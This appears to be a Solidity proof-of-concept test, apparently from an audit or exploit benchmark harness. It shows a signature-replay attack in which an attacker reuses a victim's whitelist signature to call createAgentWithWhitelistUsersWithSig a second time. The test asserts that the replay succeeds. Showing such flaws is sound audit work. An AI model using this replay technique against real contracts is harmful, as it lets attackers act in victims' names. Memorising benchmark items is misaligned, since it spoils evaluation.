// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_11_L08_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim());
        nft.mint(victim(), 1);
    }

    function victim() private pure returns (address) {
        return vm.addr(0xA11CE);
    }

    function attacker() private pure returns (address) {
        return vm.addr(0xBAD);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _setup();

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";

        // victim signs the whitelist agent creation request
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // victim performs the legitimate call (uses the signature on-chain)
        vm.startPrank(victim());
        blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 1, sig);
        vm.stopPrank();

        // attacker replays the same signature
        _attacker(attacker());
        vm.startPrank(attacker());
        bool ok = true;
        try blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 1, sig) {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        // harmful outcome: replayed signature accepted again (second agent created for victim)
        assertTrue(ok, "replay of whitelist signature was blocked");
    }
}
